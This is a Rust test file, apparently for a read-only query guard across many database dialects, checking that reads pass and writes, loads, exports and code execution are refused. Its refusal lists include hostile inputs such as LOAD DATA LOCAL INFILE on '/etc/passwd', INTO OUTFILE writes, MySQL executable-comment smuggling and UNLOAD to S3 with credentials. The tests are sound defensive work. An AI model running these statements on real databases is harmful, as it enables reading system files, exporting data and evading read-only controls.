        "$accumulator",
        "$code",
        "$scope",
        "mapreduce",
        "$mapreduce",
        "$out",
        "$merge",
        "$_internalJs",
        "$internalOperator",
    ] {
        // The prefixes `$_` and `$internal` are matched as written.
        let prefixed = operator.starts_with("$_") || operator.starts_with("$internal");
        let spellings = if prefixed {
            vec![operator.to_string()]
        } else {
            vec![
                operator.to_string(),
                operator.to_ascii_uppercase(),
                other_case(operator),
            ]
        };
        for spelled in spellings {
            refused(QueryLanguage::Mql, &format!("db.a.find({{x:{{'{spelled}':1}}}})"));
            refused(QueryLanguage::Mql, &format!("db.a.find({{}}, {{'{spelled}':1}})"));
            refused(
                QueryLanguage::Mql,
                &format!("db.a.aggregate([{{$project:{{a:{{'{spelled}':1}}}}}}])"),
            );
            refused(
                QueryLanguage::Mql,
                &format!("{{\"find\":\"a\",\"filter\":{{\"x\":[{{\"{spelled}\":1}}]}}}}"),
            );
        }
    }
    // Operators the guard does not list stay ordinary keys.
    for operator in ["$expr", "$regex", "$elemMatch", "$lookupX", "$Internal", "$INTERNALx"] {
        reads(QueryLanguage::Mql, &format!("db.a.find({{x:{{'{operator}':1}}}})"));
    }
}

#[test]
fn mango_allows_each_listed_option_and_no_other_spelling() {
    for (key, value) in [
        ("fields", "[\"a\"]"),
        ("sort", "[\"a\"]"),
        ("limit", "1"),
        ("skip", "1"),
        ("use_index", "\"i\""),
        ("bookmark", "\"b\""),
        ("r", "1"),
        ("stale", "\"ok\""),
        ("update", "true"),
        ("stable", "true"),
        ("execution_stats", "true"),
        ("conflicts", "true"),
        ("database", "\"people\""),
    ] {
        reads(
            QueryLanguage::Mango,
            &format!("{{\"selector\": {{}}, \"{key}\": {value}}}"),
        );
        refused(
            QueryLanguage::Mango,
            &format!("{{\"selector\": {{}}, \"{}\": {value}}}", other_case(key)),
        );
    }
    refused(QueryLanguage::Mango, "{\"Selector\": {}}");
}

#[test]
fn firestore_allows_each_listed_key_operator_and_value_type_and_no_other_spelling() {
    for (key, value) in [
        ("select", r#"["a"]"#),
        ("where", "[]"),
        ("orderBy", r#"[["a", "asc"]]"#),
        ("limit", "1"),
        ("offset", "1"),
        ("parent", r#""users/alice""#),
    ] {
        reads(
            QueryLanguage::Firestore,
            &format!(r#"{{"collection": "c", "{key}": {value}}}"#),
        );
        refused(
            QueryLanguage::Firestore,
            &format!(r#"{{"collection": "c", "{}": {value}}}"#, other_case(key)),
        );
    }
    reads(QueryLanguage::Firestore, r#"{"collectionGroup": "c"}"#);
    refused(QueryLanguage::Firestore, r#"{"Collection": "c"}"#);
    refused(QueryLanguage::Firestore, r#"{"collectiongroup": "c"}"#);
    for (operator, value) in [
        ("==", "1"),
        ("!=", "1"),
        ("<", "1"),
        ("<=", "1"),
        (">", "1"),
        (">=", "1"),
        ("in", "[1]"),
        ("not-in", "[1]"),
        ("array-contains", "1"),
        ("array-contains-any", "[1]"),
    ] {
        reads(
            QueryLanguage::Firestore,
            &format!(r#"{{"collection": "c", "where": [["a", "{operator}", {value}]]}}"#),
        );
    }
    for operator in ["is-null", "is-not-null", "is-nan", "is-not-nan"] {
        reads(
            QueryLanguage::Firestore,
            &format!(r#"{{"collection": "c", "where": [["a", "{operator}"]]}}"#),
        );
        refused(
            QueryLanguage::Firestore,
            &format!(
                r#"{{"collection": "c", "where": [["a", "{}"]]}}"#,
                operator.to_ascii_uppercase()
            ),
        );
    }
    for operator in ["IN", "Not-in", "Array-contains", "array_contains", "=", "<>"] {
        refused(
            QueryLanguage::Firestore,
            &format!(r#"{{"collection": "c", "where": [["a", "{operator}", 1]]}}"#),
        );
    }
    for (kind, value) in [
        ("timestamp", "2024-01-01T00:00:00Z"),
        ("reference", "users/alice"),
        ("bytes", "3q0="),
    ] {
        reads(
            QueryLanguage::Firestore,
            &format!(r#"{{"collection": "c", "where": [["a", "==", {{"{kind}": "{value}"}}]]}}"#),
        );
        refused(
            QueryLanguage::Firestore,
            &format!(
                r#"{{"collection": "c", "where": [["a", "==", {{"{}": "{value}"}}]]}}"#,
                other_case(kind)
            ),
        );
    }
    for direction in ["ASC", "Desc", "ascending", "descending"] {
        refused(
            QueryLanguage::Firestore,
            &format!(r#"{{"collection": "c", "orderBy": [["a", "{direction}"]]}}"#),
        );
    }
}

#[test]
fn vector_allows_each_listed_key_and_no_other_spelling() {
    for (key, value) in [
        ("collection", r#""docs""#),
        ("vector", "[0.5]"),
        ("ids", r#"["a"]"#),
        ("filter", "{}"),
        ("limit", "1"),
        ("fields", r#"["a"]"#),
        ("namespace", r#""eu""#),
        ("using", r#""text""#),
        ("include_vectors", "true"),
    ] {
        reads(QueryLanguage::Vector, &format!("{{\"{key}\": {value}}}"));
        refused(QueryLanguage::Vector, &format!("{{\"{}\": {value}}}", other_case(key)));
    }
}

#[test]
fn solr_allows_each_listed_key_parameter_parser_and_transformer_and_no_other_spelling() {
    for (key, value) in [
        ("collection", r#""people""#),
        ("query", r#""*:*""#),
        ("filter", r#""a:1""#),
        ("fields", r#""id""#),
        ("sort", r#""id asc""#),
        ("limit", "1"),
        ("offset", "1"),
        ("facet", "{}"),
        ("params", "{}"),
        ("queries", r#"{"q": "a:1"}"#),
    ] {
        reads(QueryLanguage::Solr, &format!("{{\"{key}\": {value}}}"));
        refused(QueryLanguage::Solr, &format!("{{\"{}\": {value}}}", other_case(key)));
    }
    for parameter in [
        "df",
        "q.op",
        "sow",
        "qf",
        "mm",
        "mm.autoRelax",
        "pf",
        "pf2",
        "pf3",
        "ps",
        "ps2",
        "ps3",
        "qs",
        "tie",
        "bq",
        "bf",
        "boost",
        "uf",
        "lowercaseOperators",
        "stopwords",
        "q.alt",
    ] {
        reads(QueryLanguage::Solr, &format!(r#"{{"params": {{"{parameter}": "x"}}}}"#));
        refused(
            QueryLanguage::Solr,
            &format!(r#"{{"params": {{"{}": "x"}}}}"#, other_case(parameter)),
        );
    }
    reads(QueryLanguage::Solr, r#"{"params": {"defType": "edismax"}}"#);
    refused(QueryLanguage::Solr, r#"{"params": {"deftype": "edismax"}}"#);
    for parser in [
        "lucene",
        "edismax",
        "dismax",
        "func",
        "frange",
        "field",
        "term",
        "terms",
        "prefix",
        "raw",
        "bool",
        "boost",
        "complexphrase",
        "surround",
        "knn",
        "vectorSimilarity",
        "child",
        "parent",
        "collapse",
        "rerank",
        "geofilt",
        "bbox",
        "join",
        "graph",
        "mlt",
        "simple",
        "payload_score",
        "payload_check",
        "significantTerms",
        "hash",
        "minhash",
    ] {
        reads(QueryLanguage::Solr, &format!(r#"{{"query": {{"{parser}": "x"}}}}"#));
        reads(QueryLanguage::Solr, &format!(r#"{{"query": "{{!{parser}}}x"}}"#));
        refused(
            QueryLanguage::Solr,
            &format!(r#"{{"query": {{"{}": "x"}}}}"#, other_case(parser)),
        );
    }
    for transformer in [
        "docid", "shard", "explain", "child", "json", "xml", "value", "elevated", "excluded", "geo",
    ] {
        reads(QueryLanguage::Solr, &format!(r#"{{"fields": "id,[{transformer}]"}}"#));
        refused(
            QueryLanguage::Solr,
            &format!(r#"{{"fields": "id,[{}]"}}"#, other_case(transformer)),
        );
    }
    for parameter in [
        "type=lucene",
        "v=x",
        "tag=t",
        "cache=false",
        "cost=1",
        "ex=t",
        "key=k",
        "df=f",
        "q.op=AND",
        "sow=true",
        "qf=a",
        "mm=1",
        "pf=a",
        "tie=0.1",
        "bq=a",
        "bf=a",
        "boost=a",
        "uf=a",
        "f=a",
        "separator=x",
        "method=x",
        "l=1",
        "u=2",
        "incl=true",
        "incu=true",
        "b=a",
        "inOrder=true",
        "must=a",
        "should=a",
        "filter=a",
        "excludeTags=t",
        "includeTags=t",
        "topK=1",
        "preFilter=a",
        "of=a",
        "which=a",
        "filters=a",
        "score=max",
        "field=a",
        "min=a",
        "max=a",
        "sort=a",
        "nullPolicy=ignore",
        "hint=x",
        "size=1",
        "reRankQuery=a",
        "reRankDocs=1",
        "reRankWeight=1",
        "sfield=a",
        "pt=1,1",
        "d=1",
        "from=a",
        "to=b",
        "fromIndex=c",
        "traversalFilter=a",
        "maxDepth=1",
        "returnRoot=true",
        "returnOnlyLeaf=true",
        "mintf=1",
        "mindf=1",
        "maxqt=1",
        "func=a",
        "operator=AND",
        "numTerms=1",
        "workers=1",
        "worker=1",
        "partitionKeys=a",
        "sim=a",
        "tp=a",
    ] {
        reads(
            QueryLanguage::Solr,
            &format!(r#"{{"query": "{{!lucene {parameter}}}x"}}"#),
        );
    }
    for parameter in ["zkHost=x", "solrUrl=x", "Type=lucene", "TopK=1"] {
        refused(
            QueryLanguage::Solr,
            &format!(r#"{{"query": "{{!lucene {parameter}}}x"}}"#),
        );
    }
}

#[test]
fn etcd_azure_table_meilisearch_and_rtdb_allow_each_listed_key_and_no_other_spelling() {
    for (language, base, keys) in [
        (
            QueryLanguage::Etcd,
            r#""key": "a""#,
            &[("limit", "1"), ("revision", "1"), ("keys_only", "true")][..],
        ),
        (
            QueryLanguage::AzureTable,
            r#""table": "people""#,
            &[("filter", r#""a eq 1""#), ("select", r#"["a"]"#), ("top", "1")][..],
        ),
        (
            QueryLanguage::Meilisearch,
            r#""index": "movies""#,
            &[
                ("q", r#""x""#),
                ("offset", "1"),
                ("limit", "1"),
                ("cropLength", "1"),
                ("filter", r#""a = 1""#),
                ("facets", r#"["a"]"#),
                ("sort", r#"["a:asc"]"#),
                ("attributesToRetrieve", r#"["a"]"#),
                ("attributesToCrop", r#"["a"]"#),
                ("attributesToHighlight", r#"["a"]"#),
                ("attributesToSearchOn", r#"["a"]"#),
                ("locales", r#"["eng"]"#),
                ("distinct", r#""a""#),
                ("cropMarker", r#""…""#),
                ("highlightPreTag", r#""<b>""#),
                ("highlightPostTag", r#""</b>""#),
                ("showMatchesPosition", "true"),
                ("showRankingScore", "true"),
                ("showRankingScoreDetails", "true"),
                ("retrieveVectors", "true"),
                ("matchingStrategy", r#""last""#),
                ("rankingScoreThreshold", "0.5"),
            ][..],
        ),
        (
            QueryLanguage::Rtdb,
            r#""path": "users""#,
            &[("orderBy", r#""$key""#), ("limitToFirst", "1"), ("limitToLast", "1")][..],
        ),
    ] {
        reads(language, &format!("{{{base}}}"));
        for (key, value) in keys {
            reads(language, &format!("{{{base}, \"{key}\": {value}}}"));
            refused(language, &format!("{{{base}, \"{}\": {value}}}", other_case(key)));
        }
        let first = base.split('"').nth(1).unwrap();
        refused(
            language,
            &format!("{{{}}}", base.replacen(first, &other_case(first), 1)),
        );
    }
    reads(QueryLanguage::Etcd, r#"{"prefix": "a"}"#);
    refused(QueryLanguage::Etcd, r#"{"Prefix": "a"}"#);
    for (key, value) in [("startAt", "1"), ("endAt", "1"), ("equalTo", "1")] {
        reads(
            QueryLanguage::Rtdb,
            &format!(r#"{{"path": "users", "orderBy": "age", "{key}": {value}}}"#),
        );
        refused(
            QueryLanguage::Rtdb,
            &format!(
                r#"{{"path": "users", "orderBy": "age", "{}": {value}}}"#,
                other_case(key)
            ),
        );
    }
    for order in ["$key", "$value", "$priority"] {
        reads(
            QueryLanguage::Rtdb,
            &format!(r#"{{"path": "users", "orderBy": "{order}"}}"#),
        );
        refused(
            QueryLanguage::Rtdb,
            &format!(r#"{{"path": "users", "orderBy": "{}"}}"#, order.to_ascii_uppercase()),
        );
    }
    for strategy in ["last", "all", "frequency"] {
        reads(
            QueryLanguage::Meilisearch,
            &format!(r#"{{"matchingStrategy": "{strategy}"}}"#),
        );
        refused(
            QueryLanguage::Meilisearch,
            &format!(r#"{{"matchingStrategy": "{}"}}"#, other_case(strategy)),
        );
    }
    for key in ["hybrid", "vector", "media", "page", "hitsPerPage"] {
        refused(QueryLanguage::Meilisearch, &format!(r#"{{"{key}": 1}}"#));
    }
    for operator in ["eq", "ne", "gt", "ge", "lt", "le"] {
        reads(QueryLanguage::AzureTable, &format!(r#"{{"filter": "a {operator} 1"}}"#));
        refused(
            QueryLanguage::AzureTable,
            &format!(r#"{{"filter": "a {} 1"}}"#, operator.to_ascii_uppercase()),
        );
    }
    for joiner in ["and", "or"] {
        reads(
            QueryLanguage::AzureTable,
            &format!(r#"{{"filter": "a eq 1 {joiner} b eq 2"}}"#),
        );
        refused(
            QueryLanguage::AzureTable,
            &format!(r#"{{"filter": "a eq 1 {} b eq 2"}}"#, joiner.to_ascii_uppercase()),
        );
    }
    reads(QueryLanguage::AzureTable, r#"{"filter": "not a eq 1"}"#);
    refused(QueryLanguage::AzureTable, r#"{"filter": "NOT a eq 1"}"#);
    for literal in [
        "datetime'2024-01-01T00:00:00Z'",
        "guid'a455c695-df98-5678-aaaa-81d3367e5a34'",
        "X'00ff'",
        "binary'00ff'",
    ] {
        reads(QueryLanguage::AzureTable, &format!(r#"{{"filter": "a eq {literal}"}}"#));
        refused(
            QueryLanguage::AzureTable,
            &format!(r#"{{"filter": "a eq {}"}}"#, other_case(literal)),
        );
    }
}

// ---------------------------------------------------------------------------
// Each dialect's own ways to load, unload, refresh and run code: every one
// is refused in read-only mode, however it is spelled, commented or
// wrapped. (SAFE-010)
// ---------------------------------------------------------------------------

#[test]
fn mysql_loads_and_file_writes_are_refused() {
    check_refused(&[
        "LOAD DATA INFILE '/tmp/x.csv' INTO TABLE t",
        "LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE t",
        "load data local infile 'x.csv' into table t fields terminated by ','",
        "LOAD DATA LOW_PRIORITY LOCAL INFILE 'x' REPLACE INTO TABLE t",
        "LOAD DATA CONCURRENT INFILE 'x' IGNORE INTO TABLE t",
        "LOAD /* why */ DATA -- not here\n LOCAL INFILE 'x' INTO TABLE t",
        "LOAD XML LOCAL INFILE 'x.xml' INTO TABLE t",
        "`LOAD` DATA INFILE 'x' INTO TABLE t",
        "SELECT * FROM t INTO DUMPFILE '/tmp/x'",
        "SELECT * INTO OUTFILE '/tmp/x' FROM t",
        "WITH x AS (SELECT 1) SELECT * FROM x INTO OUTFILE '/tmp/x'",
        "SELECT * FROM t INTO @v",
        // MySQL runs what an executable comment holds.
        "SELECT * FROM t /*!50000 INTO OUTFILE '/tmp/x' */",
        "/*!40000 LOAD DATA LOCAL INFILE 'x' INTO TABLE t */",
        "SELECT 1 /*! , (SELECT 1 INTO OUTFILE '/tmp/x') */",
        "REPLACE INTO t VALUES (1)",
        "INSERT INTO t VALUES (1) ON DUPLICATE KEY UPDATE a = 2",
        "HANDLER t OPEN",
        "DO RELEASE_ALL_LOCKS()",
        "INSTALL PLUGIN p SONAME 'p.so'",
        "SET GLOBAL local_infile = 1",
        "FLUSH TABLES WITH READ LOCK",
        "LOCK TABLES t WRITE",
    ]);
}

#[test]
fn redshift_and_athena_unloads_and_loads_are_refused() {
    check_refused(&[
        // Redshift
        "UNLOAD ('SELECT * FROM t') TO 's3://bucket/p' IAM_ROLE 'arn:aws:iam::1:role/r'",
        "unload ('select 1') to 's3://b/' credentials 'aws_access_key_id=x'",
        "/* export */ UNLOAD ('SELECT * FROM t WHERE x = ''a''') TO 's3://b/'",
        "UNLOAD($$SELECT * FROM t$$) TO 's3://b/'",
        "COPY t FROM 's3://b/' IAM_ROLE 'arn:aws:iam::1:role/r'",
        "CALL my_proc()",
        "VACUUM t",
        "VACUUM DELETE ONLY t TO 100 PERCENT",
        "ANALYZE t",
        "ANALYZE COMPRESSION t",
        "CREATE TEMP TABLE x AS SELECT 1",
        "SELECT * INTO TEMP new_t FROM t",
        "REFRESH MATERIALIZED VIEW mv",
        "ALTER TABLE t APPEND FROM u",
        "SET search_path TO x",
        // Athena (Trino)
        "UNLOAD (SELECT * FROM t) TO 's3://b/p' WITH (format = 'PARQUET')",
        "unload(select 1) to 's3://x/'",
        "UNLOAD (WITH x AS (SELECT 1) SELECT * FROM x) TO 's3://b/'",
        "MSCK REPAIR TABLE t",
        "ALTER TABLE t ADD PARTITION (dt = '2026-01-01')",
        "CREATE TABLE x WITH (format = 'PARQUET') AS SELECT 1",
        "INSERT INTO t SELECT * FROM u",
        "OPTIMIZE t REWRITE DATA USING BIN_PACK",
        "PREPARE s FROM DELETE FROM t WHERE id = ?",
        "EXECUTE s USING 1",
        "DEALLOCATE PREPARE s",
    ]);
}

#[test]
fn hive_spark_and_databricks_maintenance_and_loads_are_refused() {
    check_refused(&[
        "MSCK REPAIR TABLE t",
        "msck /* x */ repair table db.t",
        "MSCK REPAIR TABLE t ADD PARTITIONS",
        "MSCK REPAIR TABLE t SYNC PARTITIONS",
        "MSCK TABLE t",
        "REFRESH TABLE t",
        "refresh table `db`.`t`",
        "REFRESH t",
        "REFRESH FUNCTION f",
        "REFRESH 's3://bucket/path'",
        "REFRESH FOREIGN CATALOG c",
        "REFRESH FOREIGN SCHEMA c.s",
        "REFRESH MATERIALIZED VIEW mv",
        "REFRESH STREAMING TABLE st",
        "INVALIDATE METADATA t",
        "CACHE TABLE t",
        "CACHE LAZY TABLE c AS SELECT * FROM t",
        "UNCACHE TABLE t",
        "CLEAR CACHE",
        "ADD JAR '/tmp/x.jar'",
        "ADD FILE '/tmp/x.py'",
        "LOAD DATA INPATH '/x' INTO TABLE t",
        "LOAD DATA LOCAL INPATH '/x' OVERWRITE INTO TABLE t",
        "INSERT OVERWRITE TABLE t SELECT * FROM u",
        "INSERT OVERWRITE DIRECTORY '/tmp' SELECT 1",
        "INSERT OVERWRITE LOCAL DIRECTORY '/tmp/x' SELECT * FROM t",
        // Hive's FROM-first multi-insert.
        "FROM t INSERT INTO u SELECT *",
        "FROM t INSERT OVERWRITE TABLE u SELECT a WHERE b = 1",
        "ANALYZE TABLE t COMPUTE STATISTICS",
        "ANALYZE TABLE t COMPUTE STATISTICS FOR COLUMNS a",
        "SET hive.exec.dynamic.partition = true",
        "SET spark.sql.ansi.enabled = false",
        "RESET",
        "USE db",
        "CREATE TEMPORARY FUNCTION f AS 'com.example.F'",
        "CREATE TEMPORARY VIEW v AS SELECT 1",
        "FSCK REPAIR TABLE t",
        "OPTIMIZE t ZORDER BY (a)",
        "VACUUM t RETAIN 0 HOURS",
        "RESTORE TABLE t TO VERSION AS OF 1",
        "COPY INTO t FROM 's3://b/' FILEFORMAT = CSV",
        "MERGE INTO t USING u ON t.id = u.id WHEN MATCHED THEN DELETE",
        "CONVERT TO DELTA parquet.`/p`",
        "GENERATE symlink_format_manifest FOR TABLE t",
        "SYNC TABLE t FROM hive_metastore.db.t",
        "WITH x AS (SELECT 1) INSERT OVERWRITE TABLE t SELECT * FROM x",
    ]);
}

#[test]
fn teradata_writes_macros_and_session_commands_are_refused() {
    check_refused(&[
        // Teradata's short forms.
        "INS t (1, 2)",
        "INS INTO t VALUES (1)",
        "UPD t SET a = 1",
        "DEL FROM t ALL",
        "DEL t ALL",
        "del /* all */ from t where a = 1",
        "UPDATE t SET a = 1 WHERE b = 2 ELSE INSERT INTO t (1, 2)",
        "MERGE INTO t USING u ON t.id = u.id WHEN MATCHED THEN UPDATE SET a = 1",
        "CALL p(1)",
        "EXEC m(1)",
        "EXECUTE m",
        "CREATE MACRO m AS (DELETE FROM t;)",
        "REPLACE MACRO m AS (SELECT 1;)",
        "REPLACE PROCEDURE p () BEGIN DELETE FROM t; END",
        "COLLECT STATISTICS ON t COLUMN a",
        "COLLECT STATS COLUMN (a) ON t",
        "DATABASE x",
        "SET SESSION DATABASE x",
        "SET QUERY_BAND = 'a=1;' FOR SESSION",
        "DIAGNOSTIC HELPSTATS ON FOR SESSION",
        "LOCKING TABLE t FOR WRITE DELETE FROM t",
        "LOCKING ROW FOR EXCLUSIVE SELECT * FROM t",
        "BT",
        "ET",
        "ABORT",
        "GIVE db TO other",
        "CREATE VOLATILE TABLE vt AS (SELECT 1 AS a) WITH DATA ON COMMIT PRESERVE ROWS",
        "WITH x (a) AS (SELECT 1) INS t SELECT a FROM x",
        "WITH x (a) AS (SELECT 1) UPD t SET a = 1",
        "WITH x (a) AS (SELECT 1) DEL FROM t ALL",
        "WITH x AS (SELECT 1 AS a), y AS (SELECT 2 AS b) INS t SELECT a FROM x",
    ]);
}

#[test]
fn hana_writes_loads_and_blocks_are_refused() {
    check_refused(&[
        "UPSERT t VALUES (1) WITH PRIMARY KEY",
        "upsert t (a) values (1) where a = 1",
        "REPLACE t VALUES (1) WITH PRIMARY KEY",
        "MERGE DELTA OF t",
        "CALL SYS.STATISTICS_REFRESH()",
        "CALL p()",
        "DO BEGIN DELETE FROM t; END",
        "DO (IN a INT => 1) BEGIN UPDATE t SET b = :a; END",
        "EXPORT t AS CSV INTO '/tmp/x'",
        "EXPORT ALL AS BINARY INTO '/tmp/x'",
        "IMPORT FROM CSV FILE '/tmp/x.csv' INTO t",
        "IMPORT ALL FROM '/tmp/x'",
        "LOAD t ALL",
        "UNLOAD t",
        "ALTER SYSTEM CLEAR SQL PLAN CACHE",
        "SET SCHEMA x",
        "SET 'APPLICATION' = 'x'",
        "TRUNCATE TABLE t",
        "LOCK TABLE t IN EXCLUSIVE MODE",
        "CREATE LOCAL TEMPORARY TABLE #t (a INT)",
        "SELECT * FROM t FOR UPDATE NOWAIT",
        "SELECT \"S\".\"NEXTVAL\" FROM DUMMY",
        "WITH x AS (SELECT 1 AS a FROM DUMMY) UPSERT t SELECT a FROM x",
    ]);
}

#[test]
fn db2_data_change_references_admin_calls_and_session_commands_are_refused() {
    check_refused(&[
        // A data change inside a FROM clause.
        "SELECT * FROM FINAL TABLE (INSERT INTO t VALUES (1))",
        "SELECT * FROM NEW TABLE (UPDATE t SET a = 1)",
        "SELECT * FROM OLD TABLE (DELETE FROM t)",
        "select id from final table ( insert into t (a) values (1) )",
        "WITH x AS (SELECT * FROM OLD TABLE (DELETE FROM t)) SELECT * FROM x",
        "SELECT * FROM t WHERE id IN (SELECT id FROM OLD TABLE (DELETE FROM u))",
        "CALL SYSPROC.ADMIN_CMD('REORG TABLE t')",
        "CALL SYSPROC.ADMIN_CMD('EXPORT TO /tmp/x OF DEL SELECT * FROM t')",
        "SET CURRENT SCHEMA x",
        "SET SCHEMA x",
        "SET CURRENT ISOLATION = RR",
        "LOCK TABLE t IN EXCLUSIVE MODE",
        "DECLARE GLOBAL TEMPORARY TABLE session.t (a INT)",
        "TRUNCATE TABLE t IMMEDIATE",
        "REFRESH TABLE mqt",
        "MERGE INTO t USING (VALUES (1)) AS u (a) ON t.a = u.a WHEN NOT MATCHED THEN INSERT VALUES (u.a)",
        "BEGIN ATOMIC DELETE FROM t; END",
        "VALUES NEXT VALUE FOR s",
        "SELECT * FROM t WITH RS USE AND KEEP EXCLUSIVE LOCKS",
        "SELECT * FROM t FOR UPDATE WITH RS",
    ]);
}

#[test]
fn more_firebird_writes_and_psql_are_refused() {
    check_refused(&[
        "EXECUTE BLOCK AS BEGIN DELETE FROM T; END",
        "execute block returns (x int) as begin x = 1; suspend; end",
        "EXECUTE PROCEDURE P",
        "EXECUTE PROCEDURE P (1, 2) RETURNING_VALUES :X",
        "UPDATE OR INSERT INTO T VALUES (1) MATCHING (A)",
        "MERGE INTO T USING S ON T.ID = S.ID WHEN MATCHED THEN DELETE",
        "SET GENERATOR G TO 1",
        "ALTER SEQUENCE S RESTART WITH 1",
        "RECREATE TABLE T (A INT)",
        "CREATE OR ALTER PROCEDURE P AS BEGIN END",
        "COMMENT ON TABLE T IS 'x'",
        "SET TRANSACTION READ WRITE",
        "INSERT INTO T DEFAULT VALUES RETURNING A",
        "DELETE FROM T WHERE A = 1 RETURNING A",
        "WITH X AS (SELECT 1 AS A FROM RDB$DATABASE) UPDATE T SET A = 1",
        "DECLARE EXTERNAL FUNCTION F RETURNS INT ENTRY_POINT 'f' MODULE_NAME 'm'",
        "ALTER DATABASE ADD DIFFERENCE FILE 'x'",
        "SET STATISTICS INDEX I",
        "GRANT SELECT ON T TO PUBLIC",
    ]);
}

#[test]
fn writing_a_plan_into_a_table_is_refused() {
    // Oracle's and Db2's EXPLAIN PLAN, and Db2's EXPLAIN ALL, insert the
    // plan into explain tables.
    check_refused(&[
        "EXPLAIN PLAN FOR SELECT * FROM t",
        "EXPLAIN PLAN SET STATEMENT_ID = 'x' INTO plan_table FOR SELECT * FROM t",
        "EXPLAIN ALL FOR SELECT * FROM t",
        "EXPLAIN PLAN FOR DELETE FROM t",
    ]);
}

#[test]
fn reads_after_common_table_expressions_stay_reads() {
    check(
        &[
            "WITH x AS (SELECT 1 AS a) SELECT a FROM x",
            "WITH x (a) AS (SELECT 1) SELECT a FROM x",
            "WITH x AS (SELECT 1 AS a), y AS (SELECT 2 AS b) SELECT * FROM x, y",
            "WITH RECURSIVE r (n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM r WHERE n < 5) SELECT n FROM r",
            "WITH x AS MATERIALIZED (SELECT 1 AS a) SELECT a FROM x",
            "WITH x AS NOT MATERIALIZED (SELECT 1 AS a) SELECT a FROM x",
            "WITH x AS (SELECT 1 AS a) (SELECT a FROM x)",
            "WITH x AS (SELECT 1 AS a) VALUES (1)",
            "WITH x AS (SELECT 1 AS a) TABLE x",
            // ClickHouse's WITH of expressions.
            "WITH 5 AS n SELECT n",
            "WITH (SELECT max(a) FROM t) AS m, toDate(now()) AS d SELECT m, d",
            // Hive's FROM-first read.
            "WITH q AS (SELECT 1 AS a) FROM q SELECT a",
        ],
        Kind::Read,
    );
}
